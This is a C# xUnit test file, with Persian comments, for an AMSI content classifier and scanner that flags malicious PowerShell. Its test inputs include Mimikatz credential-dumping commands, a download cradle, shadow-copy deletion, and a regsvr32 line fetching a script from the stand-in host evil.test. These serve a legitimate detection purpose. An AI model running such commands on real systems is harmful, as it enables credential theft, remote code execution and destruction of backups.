using System.Diagnostics;
using System.Text;
using Manticore.Realtime.Amsi;
using Xunit;
using Xunit.Abstractions;

namespace Manticore.Tests;

/// <summary>
/// بهینه‌سازی‌های AMSI: الگوهای CultureInvariant، ساخت دلیل بدون LINQ/Distinct،
/// شمارش کاراکتر کنترلی با حلقه، و بافر بازاستفادهٔ اسکن بومی.
/// </summary>
public class AmsiClassifierTests
{
    private readonly ITestOutputHelper _output;
    public AmsiClassifierTests(ITestOutputHelper output) => _output = output;

    [Fact]
    public void Classify_CleanContent_IsClean()
    {
        Assert.Same(AmsiClassification.Clean, AmsiContentClassifier.Classify(null));
        Assert.Same(AmsiClassification.Clean, AmsiContentClassifier.Classify("   "));
        Assert.False(AmsiContentClassifier.Classify("Write-Host 'hello world'").IsMalicious);
        Assert.Equal(0, AmsiContentClassifier.Classify("Get-Date").RiskScore);
    }

    [Fact]
    public void Classify_KnownThreats_AreDetected()
    {
        var mimikatz = AmsiContentClassifier.Classify("Invoke-Mimikatz -DumpCreds");
        Assert.True(mimikatz.IsMalicious);
        Assert.Equal("Amsi.Mimikatz", mimikatz.ThreatName);
        Assert.Equal(90, mimikatz.RiskScore);

        var download = AmsiContentClassifier.Classify("(New-Object Net.WebClient).DownloadString('http://x')");
        Assert.True(download.IsMalicious);
        Assert.Equal("Amsi.DownloadCradle", download.ThreatName);

        var shadow = AmsiContentClassifier.Classify("vssadmin delete shadows /all /quiet");
        Assert.True(shadow.IsMalicious);
        Assert.Equal("Amsi.ShadowCopyDeletion", shadow.ThreatName);
    }

    [Fact]
    public void Classify_ReasonList_IsCappedAndJoined()
    {
        // محتوایی که چند الگو را هم‌زمان فعال می‌کند
        var payload = "IEX (New-Object Net.WebClient).DownloadString('http://x'); Invoke-Mimikatz; vssadmin delete shadows";
        var result = AmsiContentClassifier.Classify(payload);
        Assert.True(result.IsMalicious);
        Assert.Equal(100, result.RiskScore);
        var parts = result.Reason.Split(", ");
        Assert.InRange(parts.Length, 1, 4);
        Assert.DoesNotContain(parts, p => p.Length == 0);
        Assert.Equal(parts.Length, parts.Distinct().Count());
    }

    [Fact]
    public void Classify_Base64Nested_PayloadIsDetected()
    {
        // متن داخلی باید آن‌قدر بلند باشد که Base64 آن ≥ ۶۰ کاراکتر شود (شرط Base64Blob)
        // و خودِ متن داخلی هم یک الگوی بدنام را فعال کند.
        var inner = "Invoke-Mimikatz -DumpCreds -Command \"sekurlsa::logonpasswords\" " + new string(' ', 24);
        var encoded = Convert.ToBase64String(Encoding.UTF8.GetBytes(inner));
        Assert.True(encoded.Length >= 60, $"encoded length={encoded.Length}");
        var result = AmsiContentClassifier.Classify("$b='" + encoded + "'");
        Assert.True(result.RiskScore >= 55, $"score={result.RiskScore} reason={result.Reason}");
        Assert.Contains("Base64:", result.Reason);
    }

    [Fact]
    public void Classify_ManyCalls_IsFast()
    {
        var samples = new[]
        {
            "Write-Host 'hello'",
            "IEX (New-Object Net.WebClient).DownloadString('http://x')",
            "Invoke-Mimikatz -DumpCreds",
            "vssadmin delete shadows /all /quiet",
            "regsvr32 /s /n /u /i:http://evil.test/a.sct scrobj.dll",
            "powershell -enc SQBFAFgAIAAtAC0A",
            "Get-ChildItem C:\\Users",
        };
        var sw = Stopwatch.StartNew();
        var malicious = 0;
        for (var i = 0; i < 2000; i++)
            foreach (var s in samples)
                if (AmsiContentClassifier.Classify(s).IsMalicious) malicious++;
        sw.Stop();
        _output.WriteLine($"14000 classifications: {sw.ElapsedMilliseconds} ms (malicious={malicious})");
        Assert.True(sw.ElapsedMilliseconds < 5000, $"took {sw.ElapsedMilliseconds} ms");
    }

    [Fact]
    public void Scanner_HeuristicFallback_WorksWithoutNative()
    {
        using var scanner = new AmsiScanner("Manticore-Test");
        var clean = scanner.ScanString("Write-Host 'hello world'");
        Assert.False(clean.IsMalicious);
        Assert.Equal("Heuristic", clean.Source);

        var bad = scanner.ScanString("Invoke-Mimikatz -DumpCreds");
        Assert.True(bad.IsMalicious);
        Assert.Equal("Heuristic", bad.Source);
        Assert.Equal(32768, bad.ResultCode);

        var fromBuffer = scanner.ScanBuffer(Encoding.UTF8.GetBytes("Invoke-Mimikatz -DumpCreds"));
        Assert.True(fromBuffer.IsMalicious);
        Assert.Equal("Heuristic", fromBuffer.Source);
    }

    [Fact]
    public void Scanner_EmptyInputs_AreClean()
    {
        using var scanner = new AmsiScanner();
        Assert.False(scanner.ScanString(null).IsMalicious);
        Assert.False(scanner.ScanString("").IsMalicious);
        Assert.False(scanner.ScanBuffer(ReadOnlySpan<byte>.Empty).IsMalicious);
    }

    [Fact]
    public void Scanner_DisposeIsIdempotent_AndNativeInitializedFalseAfter()
    {
        var scanner = new AmsiScanner("Manticore-Test-Dispose");
        scanner.Dispose();
        scanner.Dispose();
        Assert.False(scanner.NativeInitialized);
        // پس از Dispose اسکن هیوریستیک باید هنوز کار کند (بدون استثنا).
        Assert.False(scanner.ScanString("hello").IsMalicious);
    }
}
